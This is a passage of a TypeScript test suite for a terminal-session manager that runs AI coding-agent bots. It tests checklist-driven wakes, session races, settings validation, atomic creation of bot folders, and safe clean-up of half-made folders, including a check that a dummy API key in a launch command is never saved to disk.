                relations: quiet,
                sessionFolders: { list: () => [] },
                inbox: quiet,
                checklists,
                remoteHosts: () => [],
                bots: () => h.bots
            } as unknown as ControlApiDeps)
            const id = api.createChecklist({ title: 'Trip', items: ['First', { text: 'Pick', assignee: 'bot:ops' }], client: 't617' }).checklist.id
            api.updateChecklistItem(id, 2, { ask: { text: 'Colour?' } })
            api.answerChecklistItem(id, 2, 'blue', 't617')
            let release!: () => void
            const gate = new Promise<void>((r) => (release = r))
            const send = h.bots['deps'].send
            h.bots['deps'].send = async (...args) => {
                await gate
                return send(...args)
            }
            const wake = api.startWakeAfterAnswer(id, 2, 't617')
            return { api, checklists, h, id, wake, release }
        }

        // the item above is removed: «Item #2» would name another place now
        const moved = make()
        await new Promise((r) => setTimeout(r, 20))
        moved.api.removeChecklistItem(moved.id, 1)
        moved.release()
        expect(await moved.wake.done).toMatchObject({ status: 'failed', note: expect.stringContaining('superseded') })
        expect(moved.h.sent).toEqual([])

        // given to another bot meanwhile: the old one never hears the answer
        const reassigned = make()
        await new Promise((r) => setTimeout(r, 20))
        reassigned.api.updateChecklistItem(reassigned.id, 2, { assignee: 'bot:qa' })
        reassigned.release()
        expect(await reassigned.wake.done).toMatchObject({ status: 'failed', note: expect.stringContaining('superseded') })
        expect(reassigned.h.sent).toEqual([])

        // checked off meanwhile
        const closed = make()
        await new Promise((r) => setTimeout(r, 20))
        closed.api.updateChecklistItem(closed.id, 2, { done: true })
        closed.release()
        expect(await closed.wake.done).toMatchObject({ status: 'failed', note: expect.stringContaining('superseded') })

        // nothing changed: typed with its number
        const same = make()
        same.release()
        expect(await same.wake.done).toMatchObject({ status: 'typed' })
        expect(same.h.sent.map((s) => s.text)).toEqual(['[Item #2 «Pick» answered] blue'])
    })

    test('review 5 — a mark asked for while a wake opens a session is refused: no second session for the bot', async () => {
        const h = harness()
        createBotHome(h.root, { name: 'ops' })
        h.sessions.push({ id: 'b' })
        const waking = h.bots.wake('ops', 'hi', 'api', { client: 't617' })
        const marking = h.bots.setSessionBot('b', 'ops').catch((error: unknown) => error)
        expect(await waking).toMatchObject({ status: 'opened', sessionId: 's-open-1' })
        expect(await marking).toMatchObject({ status: 409, code: 'bot_sessions_open_from_the_bot' })
        expect(h.sessions.filter((s) => s.bot === 'ops').map((s) => s.id)).toEqual(['s-open-1'])

        // a session marked while a wake waits on resumeCommand: the wake types into it instead of opening a second
        const h2 = harness()
        createBotHome(h2.root, { name: 'ops' })
        writeBotSession(path.join(h2.root, 'ops'), { agent: 'claude', conversationId: CONVERSATION, at: 1 })
        const resume = h2.bots['deps'].resumeCommand
        h2.bots['deps'].resumeCommand = async (...args) => {
            h2.sessions.push({ id: 'late', bot: 'ops' })
            return resume(...args)
        }
        expect(await h2.bots.wake('ops', 'hi', 'api', { client: 't617' })).toMatchObject({ status: 'typed', sessionId: 'late' })
        expect(h2.opened).toEqual([])
    })

    test('review 6 — session.json keeps the agent, the conversation and the command\'s program only', () => {
        const h = harness()
        createBotHome(h.root, { name: 'ops' })
        h.sessions.push({ id: 'a', bot: 'ops' })
        h.bots.noteSession({ id: 'a', bot: 'ops', cliToolName: 'claude', cliSessionId: CONVERSATION, cliCommand: 'ANTHROPIC_API_KEY=sk-ant-secret claude --model opus' })
        const file = path.join(h.root, 'ops', '.climanager', 'session.json')
        expect(fs.readFileSync(file, 'utf-8')).not.toContain('sk-ant-secret')
        expect(JSON.parse(fs.readFileSync(file, 'utf-8'))).toEqual({ agent: 'claude', conversationId: CONVERSATION, at: expect.any(Number) })
        h.bots.noteSession({ id: 'a', bot: 'ops', cliToolName: 'claude', cliSessionId: CONVERSATION, cliCommand: 'cldy --model opus --append-system-prompt-file ~/secret.md' })
        expect(JSON.parse(fs.readFileSync(file, 'utf-8'))).toEqual({ agent: 'claude', conversationId: CONVERSATION, command: 'cldy', at: expect.any(Number) })
    })

    test('review 7 — «none» is no bot name: it clears a mark, so it cannot be made', () => {
        expect(isBotName('none')).toBe(false)
        expect(createBotHome(tempDir(), { name: 'none' })).toMatchObject({ ok: false, code: 'bad_name' })
        expect(isBotName('nonet')).toBe(true)
    })

    test('review 8 — Settings botsFolder: absolute, ~ or ~/… only; a relative path is refused, not silently ignored', () => {
        expect(applySettingsPatch(undefined, { botsFolder: 'relative/bots' })).toMatchObject({ ok: false, status: 400, code: 'bad_setting' })
        expect(applySettingsPatch(undefined, { botsFolder: './bots' })).toMatchObject({ ok: false, status: 400 })
        expect(applySettingsPatch(undefined, { botsFolder: '~/bots' })).toMatchObject({ ok: true, next: { botsFolder: '~/bots' } })
        expect(applySettingsPatch(undefined, { botsFolder: '/srv/bots' })).toMatchObject({ ok: true, next: { botsFolder: '/srv/bots' } })
        expect(applySettingsPatch({ botsFolder: "/srv/bots" } as unknown as UserSettings, { botsFolder: null })).toMatchObject({ ok: true })
        expect(isBotsFolder('~')).toBe(true)
        expect(isBotsFolder('bots')).toBe(false)
        expect(SETTINGS_INDEX).toContainEqual(expect.objectContaining({ category: 'agents', title: 'Bots folder' }))
    })

    test('review 2-② — making a home is all or nothing: a write that fails leaves no half home and the name free', () => {
        const root = tempDir()
        const failing = (file: string, body: string): void => {
            if (file.endsWith('MEMORY.md')) throw new Error('disk full')
            fs.writeFileSync(file, body)
        }
        expect(() => createBotHome(root, { name: 'ops', soul: 'I watch.' }, failing)).toThrow('disk full')
        expect(fs.readdirSync(root)).toEqual([])
        expect(listBotNames(root)).toEqual([])
        expect(createBotHome(root, { name: 'ops', soul: 'I watch.', command: 'codex' })).toMatchObject({ ok: true })
        expect(fs.readdirSync(root)).toEqual(['ops'])
        expect(fs.readdirSync(path.join(root, 'ops')).sort()).toEqual(['MEMORY.md', 'SOUL.md', 'bot.json'])
        // a folder that appears while the files are written wins: refused, nothing moved over it, no staging left
        const root2 = tempDir()
        const racing = (file: string, body: string): void => {
            fs.writeFileSync(file, body)
            if (file.endsWith('SOUL.md')) fs.mkdirSync(path.join(root2, 'ops'))
        }
        expect(createBotHome(root2, { name: 'ops' }, racing)).toMatchObject({ ok: false, code: 'bot_exists' })
        expect(fs.readdirSync(root2)).toEqual(['ops'])
        expect(fs.readdirSync(path.join(root2, 'ops'))).toEqual([])
    })

    test('review 2-③ — a first message refused on a new or resumed session answers the wake with that refusal (409)', async () => {
        const h = harness()
        createBotHome(h.root, { name: 'ops' })
        const open = h.bots['deps'].open
        h.bots['deps'].open = async (input) => ({ ...(await open(input)), promptSent: false, promptRefused: { status: 409, code: 'input_busy', message: 'The input box already has text.' } })
        await expect(h.bots.wake('ops', 'hi', 'api', { client: 't617' })).rejects.toMatchObject({ status: 409, code: 'input_busy', message: expect.stringContaining('its first message was not sent') })
        // text already reached the terminal: not «not sent»
        h.sessions.splice(0)
        h.bots['deps'].open = async (input) => ({ ...(await open(input)), promptSent: false, promptRefused: { status: 409, code: 'awaiting_input', message: 'A question came up.', written: true } })
        await expect(h.bots.wake('ops', 'hi', 'api', { client: 't617' })).rejects.toMatchObject({ message: expect.stringMatching(/may already be in it(?!.*was not sent)/) })
        h.bots['deps'].open = async (input) => ({ ...(await open(input)), promptSent: false, promptRefused: { status: 409, code: 'input_busy', message: 'The input box already has text.' } })
        // through the Control API (the route's code and the MCP tool's error)
        const data: Record<string, unknown> = { workspaces: [] }
        const keyStore = { get: (key: string) => data[key], set: (key: string, value: unknown) => void (data[key] = value) }
        const quiet = new Proxy({}, { get: () => () => false })
        const api = new ControlApiService({
            store: keyStore,
            terminals: Object.assign(new EventEmitter(), { events: new EventEmitter(), hasTerminal: () => false }),
            mirror: quiet, broadcast: () => {}, hookStatus: () => null, relations: quiet,
            sessionFolders: { list: () => [] }, inbox: quiet, checklists: new ChecklistStore(keyStore), remoteHosts: () => [],
            bots: () => h.bots
        } as unknown as ControlApiDeps)
        h.sessions.splice(0)
        await expect(api.wakeBot('ops', 'hi', { client: 't617' })).rejects.toMatchObject({ status: 409, code: 'input_busy' })
    })

    test('review 2-④ — the input box and the request are looked at again right before typing, after every wait', async () => {
        const sessionId = 's-1'
        const data: Record<string, unknown> = { workspaces: [{ id: 'ws', name: 'W', path: '/tmp/w', sessions: [{ id: sessionId, name: 'x', cliToolName: 'claude' }] }] }
        const keyStore = { get: (key: string) => data[key], set: (key: string, value: unknown) => void (data[key] = value) }
        const written: string[] = []
        let flushes = 0
        let onThirdFlush: () => void = () => {}
        let typed = ''
        const mirror = new Proxy({
            flush: async () => {
                flushes++
                if (flushes === 3) onThirdFlush()
            },
            inputBox: () => ({ typed, suggestion: '' }),
            showsAwaitingInput: () => false,
            hasExited: () => false,
            bracketedPaste: () => false
        } as Record<string, unknown>, { get: (target, key: string) => target[key] ?? (() => false) })
        const api = new ControlApiService({
            store: keyStore,
            terminals: Object.assign(new EventEmitter(), { events: new EventEmitter(), hasTerminal: () => true, writeInput: (_id: string, d: string) => void written.push(d) }),
            mirror, broadcast: () => {}, hookStatus: () => null, relations: new Proxy({}, { get: () => () => false }),
            sessionFolders: { list: () => [] }, inbox: new Proxy({}, { get: () => () => false }), checklists: new ChecklistStore(keyStore), remoteHosts: () => []
        } as unknown as ControlApiDeps)
        const typeAndSubmit = (input: Record<string, unknown>): Promise<boolean> => api['typeAndSubmit'](sessionId, { text: 'wake up', submit: true, ...input })

        // flushes: 1 the first look · 2 paste placeholders · 3 the last look, right before the keys
        // someone types while the wake waits (after the first look): nothing is typed
        onThirdFlush = () => { typed = 'half typed' }
        await expect(typeAndSubmit({ refuseDraft: true })).rejects.toMatchObject({ status: 409, code: 'input_busy' })
        expect(written).toEqual([])

        // a newer answer arrives while it waits: nothing is typed
        flushes = 0
        typed = ''
        let wanted = true
        onThirdFlush = () => { wanted = false }
        await expect(typeAndSubmit({ refuseDraft: true, stillWanted: () => wanted })).rejects.toMatchObject({ status: 409, code: 'superseded' })
        expect(written).toEqual([])

        // nothing changed: typed and Enter pressed
        flushes = 0
        onThirdFlush = () => {}
        expect(await typeAndSubmit({ refuseDraft: true, stillWanted: () => true })).toBe(true)
        expect(written).toEqual(['wake up', '\r'])
    })

    test('review 2-⑤ — swapping two sessions\' bots is refused at once; the lanes work after', async () => {
        const h = harness()
        createBotHome(h.root, { name: 'alpha' })
        createBotHome(h.root, { name: 'beta' })
        h.sessions.push({ id: 'a', bot: 'alpha' }, { id: 'b', bot: 'beta' })
        const timeout = new Promise((_, reject) => setTimeout(() => reject(new Error('the swaps waited on each other')), 2000))
        const results = await Promise.race([Promise.allSettled([h.bots.setSessionBot('a', 'beta'), h.bots.setSessionBot('b', 'alpha')]), timeout]) as PromiseSettledResult<unknown>[]
        expect(results.map((r) => (r as PromiseRejectedResult).reason.code)).toEqual(['bot_sessions_open_from_the_bot', 'bot_sessions_open_from_the_bot'])
        expect(await h.bots.setSessionBot('a', null)).toEqual({ sessionId: 'a', bot: null })
        expect(await h.bots.wake('beta', 'hi', 'api', { client: 't617' })).toMatchObject({ status: 'typed', sessionId: 'b' })
        expect(await h.bots.wake('alpha', 'hi', 'api', { client: 't617' })).toMatchObject({ status: 'opened' })
    })

    test('review 2-⑥ — command words are split by ASCII spaces only: a tab, other blanks and backslashes are refused', () => {
        for (const command of ['claude\t--model opus', '\tclaude', 'claude\u00a0--model', 'claude\u3000x', 'claude\u2003x', 'claude --x\\ y', 'claude\\']) {
            expect(isBotCommand(command), JSON.stringify(command)).toBe(false)
            expect(createBotHome(tempDir(), { name: 'ops', command }), JSON.stringify(command)).toMatchObject({ ok: false, code: 'bad_request' })
        }
        expect(isBotCommand('  claude   --model opus  ')).toBe(true)
    })

    test('review 3-① — a home someone makes right after the last check is never taken over: 409 bot_exists, empty or full', () => {
        for (const fill of [false, true]) {
            const root = tempDir()
            const home = path.join(root, 'ops')
            let claimed = false
            const result = createBotHome(root, { name: 'ops', soul: 'mine' }, undefined, () => {
                claimed = true
                fs.mkdirSync(home)
                if (fill) fs.writeFileSync(path.join(home, 'theirs.txt'), 'theirs\n')
            })
            expect(claimed).toBe(true)
            expect(result).toMatchObject({ ok: false, code: 'bot_exists' })
            expect(fs.readdirSync(home)).toEqual(fill ? ['theirs.txt'] : [])
            expect(fs.readdirSync(root)).toEqual(['ops'])
        }
    })

    test('review 3-② — a clear waits for the wake typing into the session: the mark is not taken off under it', async () => {
        const h = harness()
        createBotHome(h.root, { name: 'alpha' })
        h.sessions.push({ id: 's', bot: 'alpha' })
        const send = h.bots['deps'].send
        const botWhileTyping: Array<string | undefined> = []
        h.bots['deps'].send = async (...args) => {
            await new Promise((r) => setTimeout(r, 40))
            botWhileTyping.push(h.sessions.find((x) => x.id === args[0])?.bot)
            return send(...args)
        }
        const waking = h.bots.wake('alpha', 'one', 'api', { client: 't617' })
        const clearing = h.bots.setSessionBot('s', null)
        expect(await waking).toMatchObject({ status: 'typed', sessionId: 's' })
        expect(await clearing).toEqual({ sessionId: 's', bot: null })
        expect(botWhileTyping).toEqual(['alpha'])
        expect(h.sessions.find((x) => x.id === 's')?.bot).toBeUndefined()
    })

    test('review 3-③ — a working folder left by a creation that never finished is removed once stale; nothing else is touched', () => {
        const root = tempDir()
        const outside = tempDir()
        fs.writeFileSync(path.join(outside, 'keep.txt'), 'keep\n')
        const old = new Date(Date.now() - 11 * 60 * 1000)
        const ours = (dir: string, age: Date | null, extra?: string): void => {
            fs.mkdirSync(dir)
            fs.writeFileSync(path.join(dir, STAGING_MARK), stagingMarkText([{ name: 'SOUL.md', body: 'x\n' }]))
            fs.writeFileSync(path.join(dir, 'SOUL.md'), 'x\n')
            if (extra) fs.writeFileSync(path.join(dir, extra), 'theirs\n')
            if (age) fs.utimesSync(path.join(dir, STAGING_MARK), age, age)
        }
        const stale = path.join(root, '.new-ops-0123456789ab')
        const fresh = path.join(root, '.new-ops-ba9876543210')
        const unmarked = path.join(root, '.new-ops-0123456789ac')
        const withTheirs = path.join(root, '.new-ops-0123456789ad')
        const wrongMark = path.join(root, '.new-ops-0123456789ae')
        const linked = path.join(root, '.new-lnk-aaaaaaaaaaaa')
        ours(stale, old)
        ours(fresh, null)
        ours(withTheirs, old, 'notes.txt')
        fs.mkdirSync(unmarked)
        fs.writeFileSync(path.join(unmarked, 'SOUL.md'), 'x\n')
        fs.utimesSync(unmarked, old, old)
        fs.mkdirSync(wrongMark)
        fs.writeFileSync(path.join(wrongMark, STAGING_MARK), 'something else\n')
        fs.utimesSync(path.join(wrongMark, STAGING_MARK), old, old)
        fs.writeFileSync(path.join(outside, STAGING_MARK), stagingMarkText([{ name: 'keep.txt', body: 'keep\n' }]))
        fs.utimesSync(path.join(outside, STAGING_MARK), old, old)
        fs.symlinkSync(outside, linked)

        expect(listBotNames(root)).toEqual([])
        expect(fs.existsSync(stale)).toBe(false)
        expect(fs.existsSync(fresh)).toBe(true)
        // a folder of the same name without our mark is someone's: it stays, by name pattern and age alone
        expect(fs.readdirSync(unmarked)).toEqual(['SOUL.md'])
        expect(fs.readdirSync(withTheirs).sort()).toEqual([STAGING_MARK, 'SOUL.md', 'notes.txt'])
        expect(fs.readdirSync(wrongMark)).toEqual([STAGING_MARK])
        expect(fs.lstatSync(linked).isSymbolicLink()).toBe(true)
        expect(fs.readdirSync(outside).sort()).toEqual([STAGING_MARK, 'keep.txt'])
        expect(fs.readdirSync(root).filter((n) => n.startsWith('.climanager-removing-'))).toEqual([])
        // making a bot tidies the same way
        fs.utimesSync(path.join(fresh, STAGING_MARK), old, old)
        expect(createBotHome(root, { name: 'ops' })).toMatchObject({ ok: true })
        expect(fs.existsSync(fresh)).toBe(false)
        expect(fs.readdirSync(path.join(root, 'ops')).sort()).toEqual(['MEMORY.md', 'SOUL.md'])
        expect(fs.readdirSync(root).sort()).toEqual(['.new-lnk-aaaaaaaaaaaa', '.new-ops-0123456789ac', '.new-ops-0123456789ad', '.new-ops-0123456789ae', 'ops'])
    })

    test('review 5-③ — a home left halfway (the app killed before SOUL.md) is no bot, and after 10 minutes can be made again', () => {
        const root = tempDir()
        const old = new Date(Date.now() - 11 * 60 * 1000)
        const half = (name: string, age: Date | null, files: string[]): string => {
            const home = path.join(root, name)
            fs.mkdirSync(home)
            const body = (file: string): string => (file === 'SOUL.md' ? '# half\n' : '')
            const appFiles = files.filter((file) => ['SOUL.md', 'MEMORY.md', 'bot.json'].includes(file))
            fs.writeFileSync(path.join(home, STAGING_MARK), stagingMarkText(appFiles.map((name) => ({ name, body: body(name) }))))
            for (const file of files) fs.writeFileSync(path.join(home, file), body(file))
            if (age) fs.utimesSync(path.join(home, STAGING_MARK), age, age)
            return home
        }
        half('stale', old, ['MEMORY.md', 'bot.json'])
        half('withsoul', old, ['MEMORY.md', 'SOUL.md'])
        half('recent', null, ['MEMORY.md'])
        const kept = half('theirs', old, ['MEMORY.md', 'plan.md'])
        // a half home is no bot, even with SOUL.md moved in before the mark went
        expect(botExists(root, 'withsoul')).toBe(false)
        expect(listBotNames(root)).toEqual([])
        expect(fs.existsSync(path.join(root, 'stale'))).toBe(false)
        expect(fs.existsSync(path.join(root, 'withsoul'))).toBe(false)
        expect(createBotHome(root, { name: 'stale', soul: 'Back again.' })).toMatchObject({ ok: true })
        expect(fs.readFileSync(path.join(root, 'stale', 'SOUL.md'), 'utf-8')).toBe('Back again.\n')
        expect(fs.readdirSync(path.join(root, 'stale')).sort()).toEqual(['MEMORY.md', 'SOUL.md'])
        expect(listBotNames(root)).toEqual(['stale'])
        // under 10 minutes it may still be in the making; a person's file there is theirs: both stay refused
        expect(createBotHome(root, { name: 'recent' })).toMatchObject({ ok: false, code: 'bot_exists' })
        expect(createBotHome(root, { name: 'theirs' })).toMatchObject({ ok: false, code: 'bot_home_incomplete', message: expect.stringContaining(kept) })
        expect(fs.readdirSync(kept).sort()).toEqual([STAGING_MARK, 'MEMORY.md', 'plan.md'])
        // a creation that finishes leaves no mark
        expect(createBotHome(root, { name: 'whole' })).toMatchObject({ ok: true })
        expect(fs.existsSync(path.join(root, 'whole', STAGING_MARK))).toBe(false)
    })

    const markText = (): string => stagingMarkText([{ name: 'MEMORY.md', body: '' }, { name: 'SOUL.md', body: '# half\n' }])
    const eleven = (): Date => new Date(Date.now() - 11 * 60 * 1000)
    function leftHalf(root: string, name: string): string {
        const dir = path.join(root, name)
        fs.mkdirSync(dir)
        fs.writeFileSync(path.join(dir, STAGING_MARK), markText())
        fs.writeFileSync(path.join(dir, 'MEMORY.md'), '')
        fs.writeFileSync(path.join(dir, 'SOUL.md'), '# half\n')
        fs.utimesSync(path.join(dir, STAGING_MARK), eleven(), eleven())
        return dir
    }
    const asideIn = (root: string): string[] => fs.readdirSync(root).filter((n) => n.startsWith('.climanager-removing-'))

    test('review 6-① — clearing never deletes recursively: a file added before the move or before taking apart stays', () => {
        // added between the first look and the move: the second look sees it — the folder goes back whole
        const root = tempDir()
        const one = leftHalf(root, 'one')
        expect(clearLeftHalfway(root, one, Date.now(), { afterLook: (p) => fs.writeFileSync(path.join(p, 'notes.txt'), 'mine\n') })).toBe(false)
        expect(fs.readdirSync(one).sort()).toEqual([STAGING_MARK, 'MEMORY.md', 'SOUL.md', 'notes.txt'])
        expect(asideIn(root)).toEqual([])
        // added after the second look: our files go one by one, rmdir refuses, the folder goes back with the person's file
        const two = leftHalf(root, 'two')
        expect(clearLeftHalfway(root, two, Date.now(), { beforeTakingApart: (aside) => fs.writeFileSync(path.join(aside, 'notes.txt'), 'mine\n') })).toBe(false)
        expect(fs.readdirSync(two)).toEqual(['notes.txt'])
        expect(fs.readFileSync(path.join(two, 'notes.txt'), 'utf-8')).toBe('mine\n')
        expect(asideIn(root)).toEqual([])
        // a different folder put in its place after the first look (same files, same mark age): not the one looked at
        const three = leftHalf(root, 'three')
        const swapped = path.join(tempDir(), 'swapped')
        expect(clearLeftHalfway(root, three, Date.now(), {
            afterLook: (p) => {
                fs.renameSync(p, swapped)
                leftHalf(root, 'three')
            }
        })).toBe(false)
        expect(fs.readdirSync(three).sort()).toEqual([STAGING_MARK, 'MEMORY.md', 'SOUL.md'])
        // a clean one is taken apart file by file
        const four = leftHalf(root, 'four')
        expect(clearLeftHalfway(root, four, Date.now())).toBe(true)
        expect(fs.existsSync(four)).toBe(false)
        expect(asideIn(root)).toEqual([])
    })

    test('review 6-② — a clearing that fails goes back under its name; when the name is taken it waits aside for the next list', () => {
        const root = tempDir()
        const dir = leftHalf(root, 'ops')
        let aside = ''
        expect(clearLeftHalfway(root, dir, Date.now(), {
            beforeTakingApart: (moved) => {
                aside = moved
                fs.mkdirSync(dir)
                fs.chmodSync(moved, 0o555)
            }
        })).toBe(false)
        fs.chmodSync(aside, 0o755)
        expect(asideIn(root)).toEqual([path.basename(aside)])
        expect(fs.readdirSync(aside).sort()).toEqual([STAGING_MARK, 'MEMORY.md', 'SOUL.md'])
        fs.rmdirSync(dir)
        expect(listBotNames(root)).toEqual([])
        expect(asideIn(root)).toEqual([])
        // a failure with the name free (our files cannot be unlinked — macOS «uchg»): back under it, whole
        const again = leftHalf(root, 'ops')
        const lock = (dir: string, flag: string): void => {
            for (const name of ['MEMORY.md', 'SOUL.md']) execFileSync('chflags', [flag, path.join(dir, name)])
        }
        expect(clearLeftHalfway(root, again, Date.now(), { beforeTakingApart: (moved) => lock(moved, 'uchg') })).toBe(false)
        lock(again, 'nouchg')
        expect(fs.readdirSync(again).sort()).toEqual([STAGING_MARK, 'MEMORY.md', 'SOUL.md'])
        expect(asideIn(root)).toEqual([])
    })

    test('review 6-③ — a half home with someone\'s file is named: create says bot_home_incomplete with its path, the list has it', async () => {
        const h = harness()
        const dir = leftHalf(h.root, 'ops')
        fs.writeFileSync(path.join(dir, 'plan.md'), 'mine\n')
        expect(h.bots.list()).toMatchObject({ bots: [], incomplete: [{ name: 'ops', path: dir }] })
        expect(listIncompleteHomes(h.root)).toEqual([{ name: 'ops', path: dir }])
        expect(() => h.bots.create({ name: 'ops' })).toThrow(expect.objectContaining({ status: 409, code: 'bot_home_incomplete' }))
        try {
            h.bots.create({ name: 'ops' })
        } catch (error) {
            expect((error as Error).message).toContain(dir)
            expect((error as Error).message).toContain('move or delete it')
        }
        expect(fs.readdirSync(dir).sort()).toEqual([STAGING_MARK, 'MEMORY.md', 'SOUL.md', 'plan.md'])
        fs.unlinkSync(path.join(dir, 'plan.md'))
        expect(h.bots.list()).toMatchObject({ bots: [], incomplete: [] })
        expect(h.bots.create({ name: 'ops' })).toMatchObject({ name: 'ops' })
    })

    test('review 8-① — a half home whose MEMORY.md someone changed is theirs: not cleared, listed incomplete', () => {
        const root = tempDir()
        const dir = leftHalf(root, 'ops')
        fs.writeFileSync(path.join(dir, 'MEMORY.md'), '- 2026-12-17 my own note\n')
        fs.utimesSync(path.join(dir, STAGING_MARK), eleven(), eleven())
        expect(listBotNames(root)).toEqual([])
        expect(fs.readFileSync(path.join(dir, 'MEMORY.md'), 'utf-8')).toBe('- 2026-12-17 my own note\n')
        expect(listIncompleteHomes(root)).toEqual([{ name: 'ops', path: dir }])
        expect(createBotHome(root, { name: 'ops' })).toMatchObject({ ok: false, code: 'bot_home_incomplete' })
        // the same with SOUL.md replaced by one of the same size: the hash tells
        const two = leftHalf(root, 'two')
        fs.writeFileSync(path.join(two, 'SOUL.md'), '# mine\n')
        fs.utimesSync(path.join(two, STAGING_MARK), eleven(), eleven())
        expect(clearLeftHalfway(root, two, Date.now())).toBe(false)
        expect(fs.readFileSync(path.join(two, 'SOUL.md'), 'utf-8')).toBe('# mine\n')
        // a mark with no file list (an older one) makes nothing the app's
        const three = path.join(root, 'three')
        fs.mkdirSync(three)
        fs.writeFileSync(path.join(three, STAGING_MARK), 'climanager bot home in the making\n')
        fs.writeFileSync(path.join(three, 'SOUL.md'), 'x\n')
        fs.utimesSync(path.join(three, STAGING_MARK), eleven(), eleven())
        expect(clearLeftHalfway(root, three, Date.now())).toBe(false)
        expect(fs.readdirSync(three).sort()).toEqual([STAGING_MARK, 'SOUL.md'])
    })

    test('review 8-② — a file someone makes in the home right after it is claimed is never overwritten: 409 bot_exists', () => {
        const root = tempDir()
        const result = createBotHome(root, { name: 'ops', soul: 'mine', command: 'codex' }, undefined, undefined, (home) => {
            fs.writeFileSync(path.join(home, 'SOUL.md'), 'theirs\n')
        })
        expect(result).toMatchObject({ ok: false, code: 'bot_exists' })
        expect(fs.readdirSync(path.join(root, 'ops'))).toEqual(['SOUL.md'])
        expect(fs.readFileSync(path.join(root, 'ops', 'SOUL.md'), 'utf-8')).toBe('theirs\n')
        expect(fs.readdirSync(root)).toEqual(['ops'])
        // MEMORY.md, the first file in: the same
        const root2 = tempDir()
        expect(createBotHome(root2, { name: 'ops' }, undefined, undefined, (home) => fs.writeFileSync(path.join(home, 'MEMORY.md'), 'theirs\n')))
            .toMatchObject({ ok: false, code: 'bot_exists' })
        expect(fs.readdirSync(path.join(root2, 'ops'))).toEqual(['MEMORY.md'])
        expect(fs.readFileSync(path.join(root2, 'ops', 'MEMORY.md'), 'utf-8')).toBe('theirs\n')
    })

    test('review 8-③ — putting back takes the name with its own empty folder first; a file put there before the move back stays', () => {
        const root = tempDir()
        const dir = leftHalf(root, 'ops')
        const lock = (at: string, flag: string): void => {
            for (const name of ['MEMORY.md', 'SOUL.md']) execFileSync('chflags', [flag, path.join(at, name)])
        }
        let aside = ''
        expect(clearLeftHalfway(root, dir, Date.now(), {
            beforeTakingApart: (moved) => {
                aside = moved
                lock(moved, 'uchg')
            },
            beforePutBack: (placeholder) => fs.writeFileSync(path.join(placeholder, 'notes.txt'), 'mine\n')
        })).toBe(false)
        lock(aside, 'nouchg')
        expect(fs.readdirSync(dir)).toEqual(['notes.txt'])
        expect(fs.readdirSync(aside).sort()).toEqual([STAGING_MARK, 'MEMORY.md', 'SOUL.md'])
        // an empty folder made in its place before the put-back is not taken over either: the mkdir finds it
        const root2 = tempDir()
        const dir2 = leftHalf(root2, 'ops')
        let aside2 = ''
        expect(clearLeftHalfway(root2, dir2, Date.now(), {
            beforeTakingApart: (moved) => {
                aside2 = moved
                lock(moved, 'uchg')
                fs.mkdirSync(dir2)
            }
        })).toBe(false)
        lock(aside2, 'nouchg')
        expect(fs.readdirSync(dir2)).toEqual([])
        expect(fs.readdirSync(aside2).sort()).toEqual([STAGING_MARK, 'MEMORY.md', 'SOUL.md'])
    })
})
